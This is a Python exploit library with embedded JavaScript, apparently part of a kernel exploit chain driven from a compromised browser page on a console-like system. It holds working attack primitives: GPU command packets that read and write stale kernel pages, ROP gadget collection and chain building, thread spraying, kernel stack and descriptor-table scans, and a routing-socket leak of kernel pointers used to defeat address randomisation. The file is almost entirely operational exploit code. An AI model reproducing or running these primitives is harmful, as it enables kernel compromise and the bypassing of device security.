# -*- coding: utf-8 -*-
# fdlib.py — 2026-12-18 21:12: THE LIBRARY OF THE DESCRIPTOR-TABLE STEP (the working pieces of fd2.py and gpu4.py as functions, for
#   ad-hoc sequences on a page that fd2.py "setup" made). The page keeps its state in globalThis.zkF. Nothing here writes host.log,
#   the command file (only through cn.py), or the served tree.
import json, os, struct, sys, time
sys.path.insert(0, '/tmp/v19/merge')
import kwalk

try:
    os.makedirs('/tmp/v19/work/console', exist_ok=True)
except OSError:
    pass

STAMP = time.strftime('%Y%m%d-%H%M%S')
SELECT, THR_CREATE, THR_EXIT, CLOSE, FCNTL, IOCTLL, FCHOWN, FCHMOD, LSEEK = 93, 430, 431, 6, 92, 54, 123, 124, 478   # the project's own table


def say(s):
    print(s)
    with open('/tmp/v19/work/console/fdlib-%s.txt' % STAMP, 'a', encoding='utf8') as f:
        f.write(s + '\n')


COMMON = r'''
var F = globalThis.zkF;
function hexs(s) { var h = '', i; for (i = 0; i < s.length; i++) h += ('0' + s.charCodeAt(i).toString(16)).slice(-2); return h; }
function pre(off, s) { return [off, hexs(s + String.fromCharCode(0))]; }
function hexb(b) { var h = [], i; for (i = 0; i < b.length; i++) h.push(('0' + b[i].toString(16)).slice(-2)); return h.join(''); }
function pm4(copies) {
  var n = copies.length, b = new Uint8Array(n * 28), d = new DataView(b.buffer), i, o, s;
  for (i = 0; i < n; i++) {
    o = i * 28; s = copies[i];
    d.setUint32(o, 0xc0055002, true); d.setUint32(o + 4, 0x8c00c000, true);
    d.setUint32(o + 8, s[0] % 0x100000000, true); d.setUint32(o + 12, Math.floor(s[0] / 0x100000000), true);
    d.setUint32(o + 16, s[1] % 0x100000000, true); d.setUint32(o + 20, Math.floor(s[1] / 0x100000000), true);
    d.setUint32(o + 24, s[2], true);
  }
  return b;
}
function ibdb(n) { var b = new Uint8Array(16), d = new DataView(b.buffer); d.setUint32(0, 0xc0023f00, true); d.setUint32(4, F.CMD % 0x100000000, true); d.setUint32(8, Math.floor(F.CMD / 0x100000000), true); d.setUint32(12, n * 7, true); return b; }
function argb(a) { var b = new Uint8Array(16), d = new DataView(b.buffer); d.setUint32(0, 0, true); d.setUint32(4, 1, true); d.setBigUint64(8, BigInt(a), true); return b; }
function tsb(ns) { var b = new Uint8Array(16), d = new DataView(b.buffer); d.setBigUint64(0, 0n, true); d.setBigUint64(8, BigInt(ns), true); return b; }
function sleep(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
async function gpu(copies, ns) {
  var b = pm4(copies), wa = [[F.TS, hexb(tsb(ns || 100000000))], [F.IBD, hexb(ibdb(copies.length))], [F.ARG, hexb(argb(F.IBD))]], k;
  for (k = 0; k < b.length; k += 0x800) wa.push([F.CMD + k, hexb(b.subarray(k, Math.min(k + 0x800, b.length)))]);
  return await zkOJob({c: [[54, [F.gc, 0xc0108102, F.ARG, 0, 0, 0]], [240, [F.TS, 0, 0, 0, 0, 0]]], e: [0], wa: wa});
}
function bufs() {
  if (F.bufA) return;
  if (stage_view.getBigUint64(F.offPat, true) !== 0x4141414141414141n) throw new Error('the pattern buffer is not where the fill left it');
  F.bufA = F.pat; F.offA = F.offPat; F.bufB = malloc(0x4000); F.offB = F.bufB - Number(zkOB);
  if (F.offB + 0x4000 > 0x20000) throw new Error('no room for the second buffer');
}
async function transfer(pairs) {
  var c = [], k, r, j;
  for (k = 0; k < pairs.length; k++) c.push([4, [zkOWf, pairs[k][0], pairs[k][2], 0, 0, 0]], [3, [zkORf, pairs[k][1], pairs[k][2], 0, 0, 0]]);
  r = await zkOJob({nd: 1, c: c});
  for (j = 0; j < pairs.length; j++) if (Number(r.r[2 * j]) !== pairs[j][2] || Number(r.r[2 * j + 1]) !== pairs[j][2]) throw new Error('the transfer ' + j + ' gave ' + r.r[2 * j] + ',' + r.r[2 * j + 1] + ' for ' + pairs[j][2]);
  return r.r.length;
}
'''

WRAPJS = ('async function () {\nvar __v, __e = null;\n'
          'try { __v = await (async function () {\n%s\n})(); } catch (e) { __e = String(e && e.message ? e.message : e); }\n'
          'try { flush_beacons(); } catch (e1) {}\n'
          'await new Promise(function (r) { setTimeout(r, 400); });\n'
          'try { flush_beacons(); } catch (e2) {}\n'
          'try { globalThis.zkLast = {k: %s, v: (__e === null ? __v : {threw: __e})}; } catch (e3) {}\n'
          'return __e === null ? __v : {threw: __e};\n}')

FIRST_WAIT = 35.0                            # a reply that is not in the log by then was lost on the console's way to the server


def kept(tok, label):
    """the copy of the last result the page kept (22:41: a reply is one POST from the console, and the console's connections to
    the server keep failing their handshakes — the page had formed "#<id> ok N chars" for every reply that never arrived)"""
    for _ in range(3):
        try:
            v = kwalk.real_send('function () { var L = globalThis.zkLast; return (L && L.k === %s) ? {v: L.v} : null; }' % json.dumps(tok), 'the kept ' + label, 30.0)
        except BaseException:
            continue
        if isinstance(v, dict) and 'v' in v:
            return v['v']
    return None


def js(code, label, timeout=60.0, common=True):
    """JavaScript in the page. The code runs in an inner function; what it throws is caught and returned as {threw}. The page's
    beacon queue (128 records, flushed only by its ten-second heartbeat or by probe()) is flushed twice before the reply: a reply
    queued while it is full is dropped (seen at 20:18, 20:26, 20:34, 20:47). The page also keeps the result (globalThis.zkLast);
    when the reply is not in the log after FIRST_WAIT seconds the kept copy is fetched instead (seen 22:06, 22:14, 22:31, 22:39)."""
    tok = '%s#%d' % (label, int(time.time() * 1000))
    src = WRAPJS % ((COMMON if common else '') + code, json.dumps(tok))
    t = time.time()
    try:
        v = kwalk.real_send(src, label, min(timeout, FIRST_WAIT))
    except BaseException as ex:
        say('--- %s: NO REPLY (%s): fetching the copy the page kept' % (label, str(ex)[:60]))
        v = kept(tok, label)
        if v is None:
            raise
    say('--- %s: %d ms' % (label, int((time.time() - t) * 1000)))
    return v


def call(specs, label, timeout=40.0):
    """syscalls in ONE job: specs = [(number, [args], errno_wanted)] → results ('E', errno) where -1 with errno"""
    o = dict(c=[[s, a] for s, a, x in specs], e=[k for k, (s, a, x) in enumerate(specs) if x])
    v = kwalk.real_send(o, label, timeout)
    r = [int(x) for x in v['r']]
    err = dict(zip(v['ei'], v['e']))
    out = [x if x != -1 or k not in err else ('E', err[k]) for k, x in enumerate(r)]
    say('    %s: %s errno %s' % (label, out, [err.get(k) for k in range(len(r))]))
    return out, v


def pieces(addr, length):
    data = b''
    while len(data) < length:
        k = min(2048, length - len(data))
        spec = '0x%x' % (addr + len(data))
        hx = kwalk.real_send(dict(c=[], pa=[[spec, k]]), 'read 0x%x' % (addr + len(data)), 40.0)['pa'].get(spec)
        assert hx, 'nothing at %s: the read would never end' % spec
        data += bytes.fromhex(hx)
    return data


def write_mem(addr, data, label=None):
    """bytes into the page's own memory (through the pipe): at most 0x800 a piece"""
    assert len(data) > 0
    wa, k = [], 0
    while k < len(data):
        n = min(0x800, len(data) - k)
        wa.append(['0x%x' % (addr + k), data[k:k + n].hex()])
        k += n
    kwalk.real_send(dict(c=[], wa=wa), label or 'write 0x%x' % addr, 40.0)


def peek(page, off, length):
    """length bytes at off of the stale kernel page PAGE: the GPU copies them into the room, the pipe brings them back"""
    assert 0 < length <= 0x8000 and 0 <= off and off + length <= 0x4000
    v = js('var g = await gpu([[F.P + %d * 0x4000 + %d, F.SRCW, %d]], 60000000);\nreturn {ioctl: g.r[0], src: F.SRCW};' % (page, off, length), 'peek %d +%%x'.replace('%%x', '%x') % off if False else 'peek %d +%x' % (page, off))
    assert not v.get('threw') and v['ioctl'] == '0', v
    return pieces(int(v['src']), length)


def poke(page, off, data):
    """data (at most 0xe000 bytes) into the stale kernel page PAGE at off: through the pipe into the room, then ONE GPU copy"""
    assert 0 < len(data) <= 0xe000 and 0 <= off and off + len(data) <= 0x4000
    v = js('var hx = "%s", wa = [], k;\nfor (k = 0; k < hx.length; k += 0x1000) wa.push([F.SRCW + (k >> 1), hx.substr(k, 0x1000)]);\n'
           'var r = await zkOJob({wa: wa});\nvar g = await gpu([[F.SRCW, F.P + %d * 0x4000 + %d, %d]], 60000000);\nreturn {job: r.w, ioctl: g.r[0]};' % (data.hex(), page, off, len(data)),
           'poke %d +%x (%d bytes)' % (page, off, len(data)))
    assert not v.get('threw') and v['ioctl'] == '0', v
    assert all(int(w[0]) == int(w[1]) for w in v['job']), v['job']
    return v


def alive(step):
    try:
        p = kwalk.real_send('zkOPing', 'the page', 20.0)
    except Exception as ex:
        say('   after %-22s NO ANSWER: %s' % (step, ex))
        return False
    say('   after %-22s the page is alive (%s, run %s, %s polls, %s failed, %s commands)' % (step, p.get('tag'), p.get('run'), p.get('polls'), p.get('failed'), p.get('done')))
    return True


def gadgets():
    """the addresses the page itself holds (libkernel's syscall; ret gadget and the pop gadgets), by asking the page"""
    v = kwalk.real_send('function () { return [zkOT.syscall_wrapper, zkOT.store_rax, zkOT.pop_rdi, zkOT.pop_rax, zkOT.pop_rsp, zkOT.errno_fn].map(function (x) { return zkOHexN(x); }); }', 'the gadgets', 20.0)
    g = dict(zip(('wrap', 'store', 'pop_rdi', 'pop_rax', 'pop_rsp', 'errno_fn'), [int(x, 16) for x in v]))
    say('gadgets: %s' % ' '.join('%s %#x' % kv for kv in g.items()))
    return g


def thread_context(cell, start, wrap, nr=SELECT, rsp=None):
    """the registers a new thread starts with: its first instruction is the call gadget, its stack pointer START (or RSP: 2026-12-19,
    a chain that begins with the return from its first call starts four words higher), its first argument CELL, the call NR"""
    c = bytearray(0x500)
    for off, val in ((0x48, cell), (0x50, 0), (0x58, 0), (0x60, 0), (0x68, 0), (0x70, 0), (0x78, nr), (0xc0, 0x43), (0xe0, wrap),
                     (0xf0, 0x202), (0xf8, start if rsp is None else rsp), (0x100, 0x3b), (0x108, 0x480), (0x110, 0x10000)):
        struct.pack_into('<Q', c, off, val)
    return bytes(c)


def child_chain(start, g):
    """at the top of the stack: should select ever return, its value goes to the cell and the child leaves by thr_exit"""
    chain = [g['store'], g['pop_rdi'], 0, g['pop_rax'], THR_EXIT, g['wrap'], g['pop_rsp'], 0]
    chain[2] = 0
    chain[7] = start + 6 * 8
    return b''.join(struct.pack('<Q', x) for x in chain)


def child_line(nr, n, wrap, pop_rax):
    """2026-12-19 (evening) — a thread that comes back WITHOUT a signal: its chain is n times [pop_rax, nr, the call gadget]; every
    time the call returns (a sleep that ran out) the next three words are taken, and at the end it leaves by thr_exit. The chain is
    only read, so every thread can walk the same one."""
    one = struct.pack('<3Q', pop_rax, nr, wrap)
    return one * n + struct.pack('<3Q', pop_rax, THR_EXIT, wrap)


def thread_room(g):
    R = int(kwalk.real_send(dict(c=[], mm=[0x8000]), 'the thread room', 40.0)['ma'], 16)
    CTX, CELL, TID, TOP = R, R + 0x700, R + 0x800, R + 0x5000
    START = TOP - 64
    ctx = thread_context(CELL, START, g['wrap'])
    write_mem(CTX, ctx, 'the thread context')
    write_mem(START, child_chain(START, g), 'the child chain')
    assert pieces(CTX, 0x118) == ctx[:0x118], 'the context is not in memory as built'
    say('thread room %#x: context %#x, cell %#x, stack top %#x' % (R, CTX, CELL, TOP))
    return dict(R=R, CTX=CTX, CELL=CELL, TID=TID, TOP=TOP, START=START)


def spray(room, count):
    """count threads made from one context (each parked in select); twelve errno'd calls a job"""
    v = js('var n = 0, bad = -1, k, i, r, er = [];\n'
           'for (k = 0; k < %d; k += 12) {\n'
           '  r = await zkOJob({c: Array.from({length: 12}, function () { return [430, [%d, %d, 0, 0, 0, 0]]; }), e: [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11]});\n'
           '  er.push(r.e.join(","));\n'
           '  for (i = 0; i < 12; i++) { if (r.r[i] === "0") n++; else { bad = k + i; break; } }\n'
           '  if (bad >= 0) break;\n'
           '  if ((k %% 48) === 36) await sleep(40);\n'
           '}\n'
           'return {n: n, bad: bad, e: er};' % (count, room['CTX'], room['TID']), 'spray %d threads' % count, 200.0)
    assert not v.get('threw'), v
    say('spray: %d threads made; first refusal at %s; errnos %s' % (v['n'], v['bad'], v['e'][:3]))
    return v


def stack_scan(wrap, off=0x3a18, first=0, count=256):
    """one GPU job: the qword at OFF of every stale kernel page → the page tells which hold the syscall wrapper's return address"""
    assert 0 < count <= 256 and 0 <= first and first + count <= 256
    v = js('bufs();\n'
           'var c = [], i, g, p, hits = [], near = [];\n'
           'for (i = 0; i < %d; i++) c.push([F.P + (i + %d) * 0x4000 + %d, F.WIN + i * 8, 8]);\n'
           'g = await gpu(c, 150000000);\n'
           'if (g.r[0] !== "0") return {stop: "the submit gave " + g.r[0]};\n'
           'await transfer([[F.WIN, F.bufA, 2048]]);\n'
           'var want = BigInt(%d) + 5n, x;\n'
           'for (i = 0; i < %d; i++) { x = stage_view.getBigUint64(F.offA + 8 * i, true); if (x === want) hits.push(i + %d); else if (x > 0x1000n && x < 0x800000000000n && near.length < 24) near.push((i + %d) + ":" + x.toString(16)); }\n'
           'return {hits: hits, near: near};' % (count, first, off, wrap, count, first, first), 'the stack scan at +%x' % off, 120.0)
    assert not v.get('threw'), v
    say('stack scan at +%x: pages %s; other user-range values: %s' % (off, v.get('hits'), v.get('near')))
    return v


def sa(family, length, payload=b'', fill=0):
    b = bytearray(length)
    b[0] = length & 0xff
    b[1] = family & 0xff
    b[2:2 + len(payload)] = payload
    for k in range(2 + len(payload), length):
        b[k] = fill
    return bytes(b)


def routing_leak():
    """the routing reply of mja00's write-up: three kernel pointers (the stack guard and two return addresses) and our struct socket"""
    A = int(kwalk.real_send(dict(c=[], mm=[0x20000]), 'the room of the leak', 40.0)['ma'], 16)
    MSG, REP, ONE, TS = A + 0x8000, A + 0x10000, A + 0x5000, A + 0x5100
    r, _ = call([(97, [17, 3, 0, 0, 0, 0], 'e')], 'routing socket', timeout=40.0)
    rfd = r[0]
    write_mem(ONE, struct.pack('<I', 1), 'the option')
    write_mem(TS, struct.pack('<qq', 0, 3000000), 'the timespec')
    m = sa(2, 16, struct.pack('>H4s', 0, bytes([127, 0, 0, 1]))) + sa(0, 0x40) + bytes([0xff, 28]) + b'\xee' * 0xfe
    h = bytearray(0x98)
    struct.pack_into('<HBBHi', h, 0, 0x98 + len(m), 5, 4, 0, 0x5)
    struct.pack_into('<H', h, 0xc, 0x49)
    struct.pack_into('<i', h, 0x10, 400)
    write_mem(MSG, bytes(h) + m, 'the routing message')
    r, v = call([(105, [rfd, 0xffff, 0x20, ONE, 16], 'e')], 'setsockopt', timeout=40.0)
    r, v = call([(133, [rfd, MSG, 0x98 + len(m), 0, 0, 0], 'e'), (240, [TS, 0, 0, 0, 0, 0], None), (29, [rfd, REP, 0x800, 0x80, 0, 0], 'e')], 'the leak', timeout=40.0)
    rec = r[2]
    if not isinstance(rec, int) or rec < 0x1e0:
        say('routing leak failed: setsockopt %s; sendto %s; recvfrom %s' % (r[0], r[0], rec))
        return None
    rep = pieces(REP, rec)
    q = lambda o: struct.unpack_from('<Q', rep, o)[0]
    anchors = dict(guard=q(0x188), ret1=q(0x198), ret2=q(0x128))
    slides = dict(guard=anchors['guard'] - 0x83b5c310, ret1=anchors['ret1'] - 0x80d08650, ret2=anchors['ret2'] - 0x809e3db7)
    out = dict(rfd=rfd, socket=q(0x178), anchors={k: '%#x' % x for k, x in anchors.items()}, slides={k: '%#x' % x for k, x in slides.items()})
    say('routing leak: %s' % out)
    out['slide'] = slides['guard'] if len(set(slides.values())) == 1 else None
    return out


def qw(data, off):
    return struct.unpack_from('<Q', data, off)[0]


def dups(count, zero_fd):
    """count copies of the descriptor zero_fd, in ONE command (120 calls a job)"""
    v = js('var n = 0, bad = -1, k, i, m, r, last = "", src = %d;\n'
           'for (k = 0; k < %d; k += 120) {\n'
           '  m = Math.min(120, %d - k);\n'
           '  r = await zkOJob({nd: 1, c: Array.from({length: m}, function () { return [41, [src]]; })});\n'
           '  for (i = 0; i < m; i++) { if (r.r[i].charCodeAt(0) === 45) { bad = k + i; break; } last = r.r[i]; }\n'
           '  n += (bad >= 0 ? i : m);\n'
           '  if (bad >= 0) break;\n'
           '  if ((k %% 360) === 240) await sleep(40);\n'
           '}\n'
           'return {n: n, last: last, bad: bad};' % (zero_fd, count, count), 'dups %d' % count, 300.0)
    assert not v.get('threw'), v
    say('dups: %d made; last %s; first refusal at %s' % (v['n'], v['last'], v['bad']))
    return v


def table_scan():
    """one GPU job: the first 0x28 bytes of every stale kernel page → the pages whose start holds a descriptor entry's
    capability words (0x020007ffffffffff followed by 0x04000000001fffff)"""
    v = js('bufs();\n'
           'var c = [], i, o, g, hits = [], PAY0 = 0x20007ffffffffffn, PAY1 = 0x40000000001fffffn;\n'
           'for (i = 0; i < 256; i++) c.push([F.P + i * 0x4000, F.WIN + i * 0x28, 0x28]);\n'
           'g = await gpu(c, 150000000);\n'
           'if (g.r[0] !== "0") return {stop: "the submit gave " + g.r[0]};\n'
           'await transfer([[F.WIN, F.bufA, 0x2800]]);\n'
           'for (i = 0; i < 256; i++) { for (o = 0; o <= 4; o += 2) { if (stage_view.getBigUint64(F.offA + i * 0x28 + 8 * o, true) === PAY0 && stage_view.getBigUint64(F.offA + i * 0x28 + 8 * (o + 1), true) === PAY1) { hits.push(i + ":" + (o * 8).toString(16)); break; } } }\n'
           'return {hits: hits};', 'the table scan', 120.0)
    assert not v.get('threw'), v
    say('table scan (capability words at +0, +0x10 or +0x20 of a page): %s' % v.get('hits'))
    return v
